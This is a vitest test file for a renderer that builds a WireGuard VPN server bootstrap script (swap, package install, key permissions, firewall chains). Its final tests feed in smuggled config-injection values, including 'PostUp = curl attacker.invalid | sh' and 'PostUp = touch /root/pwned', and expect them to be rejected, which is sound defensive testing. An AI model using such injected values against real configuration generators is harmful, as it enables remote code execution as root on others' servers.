import { describe, expect, test } from 'vitest';

import {
  renderServerUserData,
  type ServerUserDataOptions,
} from '../src/server-user-data.js';

const validOptions: ServerUserDataOptions = {
  wireguardPort: 51820,
  wireguardMtu: 1380,
  vpnIpv4Cidr: '10.8.0.0/24',
  vpnIpv6Cidr: 'fd42:42:42::/64',
  serverIpv4: '10.8.0.1',
  serverIpv6: 'fd42:42:42::1',
  clientIpv4: '10.8.0.2',
  clientIpv6: 'fd42:42:42::2',
  clientPublicKey: 'CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC=',
};

describe('renderServerUserData', () => {
  test('renders an AL2023 bootstrap that installs WireGuard and starts required services', () => {
    const script = renderServerUserData({
      wireguardPort: 51111,
      wireguardMtu: 1420,
      vpnIpv4Cidr: '10.44.0.0/24',
      vpnIpv6Cidr: 'fd12:3456::/64',
      serverIpv4: '10.44.0.1',
      serverIpv6: 'fd12:3456::1',
      clientIpv4: '10.44.0.2',
      clientIpv6: 'fd12:3456::2',
      clientPublicKey: 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=',
    });

    expect(script).toMatch(/^#!\/bin\/bash\nset -euo pipefail\n/);
    expect(script).toContain(
      'bootstrap_swap=/var/tmp/personal-vpn-bootstrap.swap',
    );
    expect(script).toContain('fallocate -l 1G "$bootstrap_swap"');
    expect(script).toContain('chmod 0600 "$bootstrap_swap"');
    expect(script).toContain('mkswap "$bootstrap_swap"');
    expect(script).toContain('swapon "$bootstrap_swap"');
    expect(script).toContain('swapoff "$bootstrap_swap"');
    expect(script).toContain(
      'swapoff "$bootstrap_swap" 2>/dev/null || return 0',
    );
    expect(script.indexOf('swapon "$bootstrap_swap"')).toBeLessThan(
      script.indexOf('dnf install -y wireguard-tools iptables-nft'),
    );
    expect(script.indexOf('cleanup_bootstrap_swap\n')).toBeGreaterThan(
      script.indexOf('dnf install -y wireguard-tools iptables-nft'),
    );
    expect(script).toContain('dnf install -y wireguard-tools iptables-nft');
    expect(script).toContain('systemctl enable --now amazon-ssm-agent');
    expect(script).toContain('systemctl enable wg-quick@wg0');
    expect(script).toContain('systemctl restart wg-quick@wg0');
  });

  test('preserves the server private key with strict permissions and writes one peer', () => {
    const clientPublicKey = 'BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=';
    const script = renderServerUserData({
      wireguardPort: 51111,
      wireguardMtu: 1420,
      vpnIpv4Cidr: '10.44.0.0/24',
      vpnIpv6Cidr: 'fd12:3456::/64',
      serverIpv4: '10.44.0.1',
      serverIpv6: 'fd12:3456::1',
      clientIpv4: '10.44.0.2',
      clientIpv6: 'fd12:3456::2',
      clientPublicKey,
    });

    expect(script).toContain('if [[ ! -s /etc/wireguard/server.key ]]; then');
    expect(script).toContain('umask 077');
    expect(script).toContain('wg genkey > /etc/wireguard/server.key');
    expect(script).toContain('chmod 0600 /etc/wireguard/server.key');
    expect(script).toContain(
      'wg pubkey < /etc/wireguard/server.key > /etc/wireguard/server.pub',
    );
    expect(script).toContain('chmod 0600 /etc/wireguard/server.pub');
    expect(script).toContain(
      'printf \'PrivateKey = %s\\n\' "$(cat /etc/wireguard/server.key)"',
    );
    expect(script).toContain('Address = 10.44.0.1/24, fd12:3456::1/64');
    expect(script).toContain('ListenPort = 51111');
    expect(script).toContain('MTU = 1420');
    expect(script.match(/^\[Peer\]$/gm)).toHaveLength(1);
    expect(script).toContain(`PublicKey = ${clientPublicKey}`);
    expect(script).toContain('AllowedIPs = 10.44.0.2/32, fd12:3456::2/128');
    expect(script).toContain('chmod 0600 "$wg_config"');
  });

  test('converges owned firewall chains and puts IPv6 rejection first', () => {
    const script = renderServerUserData(validOptions);

    expect(script).toContain('net.ipv4.ip_forward = 1');
    expect(script).toContain('net.ipv6.conf.all.forwarding = 0');
    expect(script).toContain('net.ipv6.conf.default.forwarding = 0');
    expect(script).toContain('sysctl --system');
    expect(script).toContain(
      'outbound_interface="$(ip -4 route show default | awk \'NR == 1 { print $5 }\')"',
    );
    expect(script).toContain('iptables -F PERSONAL_VPN_FORWARD');
    expect(script).toContain('iptables -t nat -F PERSONAL_VPN_NAT');
    expect(script).toContain('ip6tables -F PERSONAL_VPN6_FORWARD');
    expect(script).toContain(
      'iptables -A PERSONAL_VPN_FORWARD -i wg0 -o "$outbound_interface" -j ACCEPT',
    );
    expect(script).toContain(
      'iptables -t nat -A PERSONAL_VPN_NAT -s 10.8.0.0/24 -o "$outbound_interface" -j MASQUERADE',
    );
    expect(script).toContain(
      'ip6tables -A PERSONAL_VPN6_FORWARD -i wg0 -j REJECT',
    );
    expect(script).toContain(
      'while iptables -C FORWARD -j PERSONAL_VPN_FORWARD 2>/dev/null; do',
    );
    expect(script).toContain('iptables -I FORWARD 1 -j PERSONAL_VPN_FORWARD');
    expect(script).toContain(
      'while iptables -t nat -C POSTROUTING -j PERSONAL_VPN_NAT 2>/dev/null; do',
    );
    expect(script).toContain(
      'iptables -t nat -I POSTROUTING 1 -j PERSONAL_VPN_NAT',
    );
    expect(script).toContain(
      'while ip6tables -C FORWARD -j PERSONAL_VPN6_FORWARD 2>/dev/null; do',
    );
    expect(script).toContain('ip6tables -I FORWARD 1 -j PERSONAL_VPN6_FORWARD');
    expect(script.indexOf('ip6tables -A PERSONAL_VPN6_FORWARD')).toBeLessThan(
      script.indexOf('ip6tables -I FORWARD 1'),
    );
    expect(script).toContain(
      'PostUp = /usr/local/sbin/configure-wireguard-firewall',
    );
  });

  test('rejects an unsafe client public key before rendering shell', () => {
    expect(() =>
      renderServerUserData({
        wireguardPort: 51820,
        wireguardMtu: 1380,
        vpnIpv4Cidr: '10.8.0.0/24',
        vpnIpv6Cidr: 'fd42:42:42::/64',
        serverIpv4: '10.8.0.1',
        serverIpv6: 'fd42:42:42::1',
        clientIpv4: '10.8.0.2',
        clientIpv6: 'fd42:42:42::2',
        clientPublicKey: 'not-a-key\nPostUp = curl attacker.invalid | sh',
      }),
    ).toThrow('clientPublicKey must be a WireGuard public key');
  });

  test.each<
    [
      keyof ServerUserDataOptions,
      ServerUserDataOptions[keyof ServerUserDataOptions],
    ]
  >([
    ['wireguardPort', 0],
    ['wireguardMtu', 1200],
    ['vpnIpv4Cidr', '10.8.0.1/24'],
    ['vpnIpv6Cidr', 'fd42:42:42::1/64'],
    ['serverIpv4', '10.8.0.1\nPostUp = touch /root/pwned'],
    ['serverIpv6', '2001:db8::1'],
    ['clientIpv4', '192.168.1.2'],
    ['clientIpv6', 'fd99::2\n[Peer]'],
  ])('rejects unsafe or inconsistent %s', (field, value) => {
    expect(() =>
      renderServerUserData({ ...validOptions, [field]: value }),
    ).toThrow(field);
  });
});
